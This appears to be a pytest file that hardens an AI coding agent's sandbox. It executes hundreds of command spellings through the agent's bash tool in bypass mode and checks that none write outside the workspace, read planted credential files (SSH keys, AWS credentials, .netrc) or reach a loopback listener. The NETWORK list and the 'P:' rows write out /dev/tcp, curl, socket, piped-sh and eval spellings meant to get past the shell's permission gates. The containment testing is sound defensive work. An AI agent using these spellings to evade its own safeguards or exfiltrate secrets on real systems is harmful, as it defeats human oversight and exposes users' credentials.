"""The shell-gate review batteries, run for real, are held by the cage alone.

``test_the_shell_gate_follows_what_the_shell_expands.py`` and
``test_bypass_refuses_what_a_review_found.py`` (four reviews) list the
spellings that walked past the shell's text gates. Those files ask the text
gates for a verdict and execute nothing. Here every spelling of both files
is EXECUTED through the engine's own tool call
(``_doc_executor.execute("bash", ...)``) in ``bypassPermissions`` and judged
by what it did, not by what a gate said:

* a write: nothing outside the session's roots changed (a digest of the
  home, the outside directories and their parent before and after), and the
  workspace configuration is unchanged;
* a read: no planted token of a masked home secret, of a workspace secret
  or of a credential store the bypass cage masks came back in the result or
  was copied into the workspace;
* the network: a listener on the host's loopback received nothing.

Once with the text gates switched off (the cage decides) and once with both
layers on (no regression). The corpus is read from the two files'
``parametrize`` marks, so a spelling added there is run here.

Measured on the base tree (4c465e3c6): the reviews' own spellings (``E:``
and ``R:`` rows) wrote nothing outside the roots and read no masked secret;
one of them read a home credential store, with the gates off. The store
reads this change closes were found by the ``P:`` rows added here, which
read every planted home file plainly, through a piped shell and through
``eval``: 30 of them with the gates off, 10 with both layers on.
"""

from __future__ import annotations

import hashlib
import os
import shutil
import socket
import subprocess
import tempfile
import threading
from pathlib import Path
from types import SimpleNamespace

import pytest

import conftest
import hermetic_install_guard
from conftest import requires_a_working_sandbox
from delfin.agent import api_client as A

SECRET = "CAGE-HOME-SECRET-7001"        # a home secret every cage masks
WS_SECRET = "CAGE-WS-SECRET-7002"       # a secret file inside the roots
STORE = "CAGE-STORE-SECRET-7003"        # a credential store masked in bypass
READABLE = "CAGE-READABLE-7004"         # unasked_read_kept.CAGE_READABLE
FAR = "CAGE-FAR-7005"                   # named like a secret, not enumerable
TOKENS = (SECRET, WS_SECRET, STORE, READABLE, FAR)
CONFIG = "{}\n"

#: Home files every cage masks (``sandbox._HOME_SECRET_DIRS``).
HOME_SECRETS = (".ssh/id_ed25519", ".netrc", ".aws/credentials",
                ".config/gh/hosts.yml", ".delfin/credentials.json")


def _git(*args, cwd):
    subprocess.run(["git", "-c", "user.name=t", "-c", "user.email=t@t",
                    *args], cwd=str(cwd), check=True,
                   capture_output=True, timeout=60)


# --- the corpus --------------------------------------------------------------

def _marks(fn):
    for mark in getattr(fn, "pytestmark", []):
        if mark.name == "parametrize":
            yield mark.args[0], [r.values[0] if hasattr(r, "values") else r
                                 for r in mark.args[1]]


def _home_rels() -> list[str]:
    """Every home-relative file the review battery plants as kept."""
    import test_bypass_refuses_what_a_review_found as R
    rels: list[str] = []
    for fn in (R.test_a_home_file_holding_credentials_is_not_read_unasked,
               R.test_the_second_reviews_home_files_are_not_read_unasked):
        for name, rows in _marks(fn):
            rels += [r for r in rows if isinstance(r, str)]
    return rels


def corpus(s) -> list[tuple[str, str]]:
    """``(id, command)`` for every spelling of the two battery files, with
    their placeholders filled for the scene ``s``."""
    import test_bypass_refuses_what_a_review_found as R
    import test_the_shell_gate_follows_what_the_shell_expands as E

    fill = {"o": s.out, "out": s.out, "ws": s.ws, "victim": s.victim,
            "h": s.home, "s": s.tree, "t": s.home / ".bashrc"}
    out: list[tuple[str, str]] = []
    for ident, cmd in E.ATTACKS:
        out.append((f"E:{ident}", E._fill(cmd, s.home, s.out)))
    for name in sorted(vars(R)):
        fn = getattr(R, name)
        if not name.startswith("test_") or not callable(fn):
            continue
        for arg, rows in _marks(fn):
            for i, row in enumerate(rows):
                if not isinstance(row, str):
                    continue
                if arg == "cmd":
                    try:
                        cmd = row.format(**fill)
                    except (KeyError, IndexError, ValueError):
                        cmd = row
                elif arg == "rel":
                    continue            # read below, eight files a command
                elif arg == "path":
                    cmd = f"cat {row}"
                elif arg == "tail":
                    cmd = f"cat ../.gitconfig{row}"
                elif arg == "pop":
                    cmd = (f"pushd {s.out}/d && pushd {s.ws} && {row} && "
                           "cat ../.gitconfig")
                elif arg == "word":
                    cmd = f"cat {row}/../.gitconfig"
                elif arg == "script":
                    cmd = f"sed -n '{row.format(o=s.out)}' {s.out}/f"
                elif arg == "opt":
                    cmd = f"ls {row} {s.out}"
                elif arg == "lead":
                    cmd = f"{row} {s.out} && git apply {s.ws}/fix.diff"
                else:
                    continue
                out.append((f"R:{name[5:45]}[{i}]", cmd))
    # Every planted home file (the masked secrets and both files' kept
    # lists), eight a command: named plainly, and in two spellings the text
    # gates do not follow (the holes of the first cage change).
    rels = [*HOME_SECRETS, *_home_rels()]
    for i in range(0, len(rels), 8):
        group = rels[i:i + 8]
        named = " ".join(f"~/'{r}'" for r in group)
        globbed = " ".join(f"{s.home}/{r[:-1]}?" for r in group
                           if " " not in r)
        quoted = " ".join(f'"$HOME/{r}"' for r in group)
        out.append((f"P:plain[{i}]", f"cat {named}"))
        out.append((f"P:pipe[{i}]", f"echo 'cat {globbed}' | sh"))
        out.append((f"P:eval[{i}]", f"x=$(eval 'for f in {quoted}; do "
                                    "cat \"$f\"; done'); echo \"$x\""))
    for i, cmd in enumerate(NETWORK):
        out.append((f"N:{i}", cmd.format(port=s.port)))
    return out


#: Direct routes out of the cage; the listener must hear none of them.
NETWORK = [
    "cat notes.txt > /dev/tcp/127.0.0.1/{port}",
    "exec 3<>/dev/tcp/127.0.0.1/{port}; echo hi >&3",
    "echo 'echo hi > /dev/tcp/127.0.0.1/{port}' | bash",
    "python3 -c \"import socket; s=socket.create_connection(('127.0.0.1', "
    "{port}), 3); s.send(b'hi')\"",
    "curl -s -m 3 --noproxy '*' http://127.0.0.1:{port}/x",
    "eval 'curl -s -m 3 --noproxy \"*\" http://127.0.0.1:{port}/x'",
]


# --- the scene ---------------------------------------------------------------

#: Directories the harness creates on first use under the home, by a
#: thread of this very process and not by a command: the Swarm tab's
#: refresh timer (``dashboard/tab_swarm._tick``, every 30 s, left running
#: by a dashboard test earlier in the same pytest process) lists the swarm
#: jobs, and ``swarm/job.state_dir`` makes ``~/.delfin/swarm_jobs`` 0700.
#: ``Path.home`` is the scene's home while a battery runs, so the new
#: directory was charged to whichever row ran in that second. They exist
#: in the scene from the start, with the mode the harness gives them, and
#: stay in the digest: a command that wrote into one is still seen.
_OWN_STATE_DIRS = ((".delfin/swarm_jobs", 0o700),)


def _own_state_dirs(home: Path) -> None:
    for rel, mode in _OWN_STATE_DIRS:
        d = home / rel
        d.mkdir(parents=True, exist_ok=True)
        d.chmod(mode)


def _build(top: Path) -> None:
    home, ws, out = top / "home", top / "ws", top / "outside"
    victim, tree = top / "victim", top / "tree"
    for d in (home / "docs", out / "dir" / "deep", out / "precious",
              out / "evil", out / "d", victim, tree,
              ws / "build" / "obj", ws / "sub" / "deep", ws / ".delfin",
              ws / "a" / "b" / "c", ws / "k=v"):
        d.mkdir(parents=True)
    for p in (out / "f", out / "precious" / "f", victim / "keep",
              out / "d" / "x.txt"):
        p.write_text("keep\n")
    _own_state_dirs(home)
    (out / "id_rsa").write_text(f"{FAR}\n")
    (out / "dir" / "deep" / "id_ed25519").write_text(f"{FAR}\n")
    for rel in HOME_SECRETS:
        (home / rel).parent.mkdir(parents=True, exist_ok=True)
        (home / rel).write_text(f"{SECRET}\n")
    for n, rel in enumerate((*_home_rels(), ".zsh_history")):
        p = home / rel
        if p.exists() or p.is_dir():
            continue
        p.parent.mkdir(parents=True, exist_ok=True)
        p.write_text(f"{token_of(rel)}:{n:03d}\n")   # one token a file
    (home / ".gitconfig").write_text(
        f"[user]\n\tname = {READABLE}\n\temail = t@example.org\n")
    (home / ".profile").write_text(f"export FROM_PROFILE={READABLE}\n")
    (top / ".gitconfig").symlink_to(home / ".gitconfig")
    (tree / "hl").symlink_to(home)
    # The workspace of both files' fixtures.
    (ws / "build" / "obj" / "a.o").write_text("object\n")
    (ws / "notes.txt").write_text("alpha\n")
    (ws / "sub" / "a.txt").write_text("one\n")
    (ws / "Makefile").write_text("all:\n\ttrue\n")
    (ws / "fix.diff").write_text(
        "--- a/f\n+++ b/f\n@@ -1 +1 @@\n-keep\n+x\n")
    (ws / "dir.txt").write_text(f"{out}/evil\n")
    (ws / "setd.sh").write_text(f"D={out}/evil\n")
    (ws / ".env").write_text(f"TOKEN={WS_SECRET}\n")
    (ws / ".delfin" / "settings.json").write_text(CONFIG)
    (ws / ".gitignore").write_text(".env\n")
    os.symlink(str(home), str(ws / "hl"))
    os.symlink(str(home / ".bashrc"), str(ws / "kl"))
    os.symlink(str(home / ".bashrc"), str(ws / "{c,d}"))
    os.symlink("sub/deep", str(ws / "lnk"))
    os.symlink("a/b/c", str(ws / "l"))
    os.symlink(".", str(ws / "dot"))
    os.symlink(str(out / "d"), str(ws / "data"))
    _git("init", "-q", "-b", "main", ".", cwd=ws)
    _git("add", "notes.txt", "sub", "Makefile", ".gitignore", cwd=ws)
    _git("commit", "-q", "-m", "init", cwd=ws)


def _under_any(rel: str, heads) -> bool:
    import fnmatch
    parts = rel.split("/")
    return any(fnmatch.fnmatchcase("/".join(parts[:i]), h)
               for i in range(1, len(parts) + 1) for h in heads)


#: ``unasked_read_kept.CAGE_READABLE`` as this change defines it; read from
#: the module where it exists, so the same partition scores the base tree.
READABLE_PINNED = (
    ".bashrc", ".bash_profile", ".bash_login", ".bash_logout",
    ".bash_aliases", ".profile", ".zshrc", ".zshenv", ".zprofile",
    ".zlogin", ".zlogout", ".kshrc", ".cshrc", ".tcshrc", ".config/fish",
    ".config/zsh",
    ".bashrc.d", ".bashrc.local", ".bash_profile.d", ".bash_profile.local",
    ".profile.d", ".profile.local", ".zshrc.d", ".zshrc.local", ".zshrc.pre",
    ".zshenv.d", ".zshenv.local", ".zprofile.local", ".zlogin.local",
    ".gitconfig", ".config/git", ".condarc", ".config/pip",
    ".pip", ".curlrc", ".wgetrc", ".yarnrc.yml", ".m2/settings.xml",
    ".gradle/gradle.properties", ".terraformrc", ".jupyter", ".ipython",
    ".Xauthority", ".ICEauthority", ".delfin", ".delfin-swarm",
    "delfin-swarm/ops", ".local/share/delfin")


def token_of(rel: str) -> str:
    """The token planted in the home file ``rel``, by what holds it:
    ``READABLE`` for a file the bypass cage leaves readable by decision,
    ``STORE`` for one it masks (a kept home entry, or a top-level name of
    the kept names), ``FAR`` for a secret name deeper in the home, which no
    cage can enumerate."""
    from delfin.agent import unasked_read_kept as K
    if _under_any(rel, getattr(K, "CAGE_READABLE", READABLE_PINNED)):
        return READABLE
    if _under_any(rel, K.HOME_KEPT) or K._NAME_RE.match(rel.split("/")[0]):
        return STORE
    return FAR


#: What DELFIN itself (this process, not a command) writes under the home
#: while it runs a tool call: its audit log, trust anchors, undo store and
#: the tunnel doors. Measured with a harmless command; left out of the digest.
_OWN_STATE = (".delfin/audit.log", ".delfin/audit.log.head",
              ".delfin/audit.log.lock", ".delfin/trust_store",
              ".delfin/workspace_state", ".delfin/approval_codes",
              ".delfin/undo", ".delfin/attention_inbox.jsonl",
              ".delfin/attention_inbox.jsonl.lock",
              ".cache/cluster-tunnel", ".config/cluster-tunnel")


def _digest(top: Path, skip: Path) -> dict:
    """Kind, mode and content of every path under ``top`` except the
    workspace ``skip`` and DELFIN's own state (:data:`_OWN_STATE`)."""
    out: dict[str, str] = {}
    own = {str(top / "home" / rel) for rel in _OWN_STATE}
    for d, dirs, files in os.walk(top, followlinks=False):
        if Path(d) == skip:
            dirs[:] = []
            continue
        dirs[:] = sorted(n for n in dirs if os.path.join(d, n) not in own)
        for name in (*dirs, *files):
            p = os.path.join(d, name)
            if p in own:
                continue
            h = hashlib.sha256(str(os.lstat(p).st_mode).encode())
            if os.path.islink(p):
                h.update(os.readlink(p).encode())
            elif os.path.isfile(p):
                with open(p, "rb") as fh:
                    h.update(fh.read())
            out[p] = h.hexdigest()
    return out


def _changed(before: dict, after: dict) -> list[str]:
    return sorted(p for p in set(before) | set(after)
                  if before.get(p) != after.get(p))


class _Listener:
    """A loopback listener on the host: what a caged command must not reach."""

    def __init__(self):
        self.sock = socket.socket()
        self.sock.bind(("127.0.0.1", 0))
        self.sock.listen(16)
        self.sock.settimeout(0.2)
        self.port = self.sock.getsockname()[1]
        self.hits = 0
        self._stop = False
        self._t = threading.Thread(target=self._loop, daemon=True)
        self._t.start()

    def _loop(self):
        while not self._stop:
            try:
                conn, _ = self.sock.accept()
            except OSError:
                continue
            self.hits += 1
            conn.close()

    def close(self):
        self._stop = True
        self._t.join(2)
        self.sock.close()


#: Variables that move a program's configuration away from the home: a CI
#: runner sets ``XDG_CONFIG_HOME`` to its real home, and a module imported
#: earlier in the same process may have set ``GIT_CONFIG_GLOBAL``. The
#: scene's home is the planted one, on every machine.
_ELSEWHERE = ("XDG_CONFIG_HOME", "XDG_CACHE_HOME", "XDG_DATA_HOME",
              "XDG_STATE_HOME", "GIT_CONFIG_GLOBAL", "GIT_CONFIG_SYSTEM",
              "GIT_CONFIG_NOSYSTEM", "GIT_CONFIG", "PIP_CONFIG_FILE",
              "PIP_INDEX_URL", "PIP_EXTRA_INDEX_URL", "CONDARC",
              "NPM_CONFIG_USERCONFIG")


def installer_names() -> list[str]:
    """The program each installer row of the review battery starts
    (``pip3.11``, ``npm.cmd``): on a machine that has one, the row would
    install for real, through the egress proxy, from the package index."""
    import test_bypass_refuses_what_a_review_found as R
    fn = R.test_a_versioned_or_suffixed_installer_is_still_an_installer
    return sorted({row.split()[0] for _arg, rows in _marks(fn)
                   for row in rows if isinstance(row, str)})


def _stub_installers(where: Path) -> str:
    """A directory holding a stand-in for every installer the battery
    names, to go first on PATH: the row runs, and reaches no index."""
    where.mkdir(parents=True, exist_ok=True)
    for name in installer_names():
        stub = where / name
        stub.write_text("#!/bin/sh\necho \"stand-in for $0: $*\"\n")
        stub.chmod(0o755)
    return str(where)


@pytest.fixture
def scene(monkeypatch):
    base = conftest.outside_tmp()
    if base is None:
        pytest.skip("no writable directory outside /tmp on this host")
    root = Path(tempfile.mkdtemp(prefix="delfin-a3b-", dir=str(base))).resolve()
    top, pristine = root / "top", root / "pristine"
    top.mkdir()
    monkeypatch.setattr(Path, "home", classmethod(lambda cls: top / "home"))
    monkeypatch.setenv("HOME", str(top / "home"))
    for name in ("DELFIN_SWARM_RUN", "CDPATH", "X", "D", *_ELSEWHERE):
        monkeypatch.delenv(name, raising=False)
    monkeypatch.setenv("PATH", _stub_installers(root / "stubs")
                       + os.pathsep + os.environ.get("PATH", ""))
    # The scene is outside /tmp on purpose; its stand-in installers are
    # stand-ins for the suite's install guard too (tests/hermetic_install_guard.py).
    hermetic_install_guard.throwaway(root)
    _build(top)
    shutil.copytree(top, pristine, symlinks=True)
    listener = _Listener()
    perms = A.KitToolPermissions(workspace=top / "ws",
                                 mode="bypassPermissions")
    s = SimpleNamespace(root=root, top=top, pristine=pristine,
                        home=top / "home", ws=top / "ws", out=top / "outside",
                        victim=top / "victim", tree=top / "tree",
                        perms=perms, port=listener.port, listener=listener)
    yield s
    listener.close()
    subprocess.run(["chmod", "-R", "u+rwX", str(root)], capture_output=True)
    shutil.rmtree(root, ignore_errors=True)


def _reset(s, everything: bool) -> None:
    """The workspace as built; with ``everything`` the rest of the scene."""
    targets = [s.top] if everything else [s.ws]
    for t in targets:
        subprocess.run(["chmod", "-R", "u+rwX", str(t)], capture_output=True)
        for entry in (list(t.iterdir()) if t == s.top else [t]):
            if entry.is_symlink() or entry.is_file():
                entry.unlink()
            else:
                shutil.rmtree(entry)
        src = s.pristine if t == s.top else s.pristine / "ws"
        shutil.copytree(src, t, symlinks=True, dirs_exist_ok=True)
    from delfin.agent import bypass_cage
    for name in ("_HEAD", "_TRACKED", "_LISTINGS", "_CERTS"):
        getattr(bypass_cage, name, {}).clear()


def _store_files(text: str) -> set[str]:
    """The planted store files whose token is in ``text``, by number."""
    import re
    return set(re.findall(re.escape(STORE) + r":(\d{3})", text))


def _tokens_in_workspace(s) -> str:
    """The text of every workspace file that holds a planted token (a
    secret copied into the workspace was read, printed or not)."""
    found = []
    for d, dirs, files in os.walk(s.ws, followlinks=False):
        for name in files:
            p = os.path.join(d, name)
            if os.path.islink(p) or name == ".env":
                continue
            try:
                with open(p, "rb") as fh:
                    data = fh.read(1 << 20)
            except OSError:
                continue
            if any(tok.encode() in data for tok in TOKENS):
                found.append(data.decode("utf-8", "replace"))
    return "\n".join(found)


KINDS = ("write", "config", "secret", "store", "network", "readable", "far")


def run_battery(s, part: int = 0, parts: int = 1) -> dict:
    """Run every ``parts``-th command of the corpus from ``part``; what
    escaped, per kind, and which planted store files were read."""
    A._doc_executor.execute("bash", {"command": "true"}, s.perms)  # warm-up
    before = _digest(s.top, s.ws)
    got: dict = {k: [] for k in KINDS}
    got.update(ran=0, store_files=set())
    for ident, cmd in corpus(s)[part::parts]:
        _reset(s, everything=False)
        hits = s.listener.hits
        raw = A._doc_executor.execute(
            "bash", {"command": cmd, "timeout_s": 20}, s.perms)
        got["ran"] += 1
        text = str(raw) + _tokens_in_workspace(s)
        if SECRET in text or WS_SECRET in text:
            got["secret"].append((ident, cmd))
        if STORE in text:
            got["store"].append((ident, cmd))
            got["store_files"] |= _store_files(text)
        if READABLE in text:
            got["readable"].append((ident, cmd))
        if FAR in text:
            got["far"].append((ident, cmd))
        if s.listener.hits != hits:
            got["network"].append((ident, cmd))
        cfg = s.ws / ".delfin" / "settings.json"
        if not cfg.is_file() or cfg.read_text() != CONFIG:
            got["config"].append((ident, cmd))
        moved = _changed(before, _digest(s.top, s.ws))
        if moved:
            got["write"].append((ident, f"{cmd} -> {moved[:3]}"))
            _reset(s, everything=True)
            A._doc_executor.execute("bash", {"command": "true"}, s.perms)
            before = _digest(s.top, s.ws)
    return got


def _report(label: str, got: dict) -> str:
    lines = [f"{label}: {got['ran']} commands; escaped writes "
             f"{len(got['write'])}, config rewrites {len(got['config'])}, "
             f"secret reads {len(got['secret'])}, credential-store reads "
             f"{len(got['store'])} ({len(got['store_files'])} files), "
             f"network {len(got['network'])}; not held by a mount: reads "
             f"of a file left readable by decision {len(got['readable'])}, "
             f"of a secret name outside the roots {len(got['far'])}"]
    for kind in ("write", "config", "secret", "store", "network"):
        lines += [f"  {kind}: {i}: {c!r}"[:400] for i, c in got[kind]]
    return "\n".join(lines)


@pytest.fixture
def gates_off(monkeypatch):
    """The shell's text gates switched off: what holds is the cage."""
    real = A._DocToolExecutor._run_permission_gate

    def _no_text_gate(self, name, args, perms, **kw):
        if name == "bash":
            return None
        return real(self, name, args, perms, **kw)

    monkeypatch.setattr(A._DocToolExecutor, "_run_permission_gate",
                        _no_text_gate)
    for name in ("_gate_bash_paths", "_gate_bash_read_paths"):
        monkeypatch.setattr(A._DocToolExecutor, name,
                            lambda self, *a, **k: None)


def _contained(got: dict) -> bool:
    return not (got["write"] or got["config"] or got["secret"]
                or got["store"] or got["network"])


PARTS = 4        # each run stays far below the per-test time limit


def test_the_corpus_holds_both_batteries_and_the_network_routes(tmp_path):
    s = SimpleNamespace(home=tmp_path / "home", ws=tmp_path / "ws",
                        out=tmp_path / "outside", victim=tmp_path / "victim",
                        tree=tmp_path / "tree", port=9)
    rows = corpus(s)
    kinds = {i.split(":", 1)[0] for i, _ in rows}
    assert kinds == {"E", "R", "P", "N"}
    assert len(rows) >= 420, len(rows)
    assert len(_home_rels()) >= 75
    # What the harness itself would create under the home is there already,
    # as the harness makes it, and inside the digest.
    _own_state_dirs(s.home)
    from delfin.agent.swarm import job as _job
    made = s.home / ".delfin" / "swarm_jobs"
    before = (made.stat().st_mode, sorted(os.listdir(made)))
    with pytest.MonkeyPatch.context() as mp:
        mp.setattr(Path, "home", classmethod(lambda cls: s.home))
        assert _job.state_dir() == made
        _job.jobs()
    assert (made.stat().st_mode, sorted(os.listdir(made))) == before
    assert not any(str(made).startswith(str(s.home / skip))
                   for skip in _OWN_STATE)
    # No row installs or downloads for real: every installer it starts has
    # a stand-in on the scene's PATH, and the network rows name the loopback.
    import re
    fetches = re.compile(
        r"(?:^|[;&|(]\s*)((?:pip|npm|conda|uv|cargo|gem|apt|apt-get|yarn|pnpm)"
        r"[\w.]*)\s+(?:install|download|add)\b")
    stubbed = set(installer_names())
    for ident, cmd in rows:
        for name in fetches.findall(cmd):
            assert name in stubbed, (ident, cmd)
        if re.search(r"\b(?:curl|wget)\b", cmd):
            assert "127.0.0.1" in cmd or "localhost" in cmd, (ident, cmd)


@requires_a_working_sandbox
@pytest.mark.parametrize("part", range(PARTS))
def test_the_batteries_are_held_by_the_cage_alone(scene, gates_off, part):
    got = run_battery(scene, part, PARTS)
    print(_report(f"cage alone (text gates off) {part + 1}/{PARTS}", got))
    assert got["ran"] >= 100
    assert _contained(got), _report("cage alone", got)


@requires_a_working_sandbox
@pytest.mark.parametrize("part", range(PARTS))
def test_the_batteries_are_held_with_both_layers(scene, part):
    got = run_battery(scene, part, PARTS)
    print(_report(f"both layers {part + 1}/{PARTS}", got))
    assert _contained(got), _report("both layers", got)
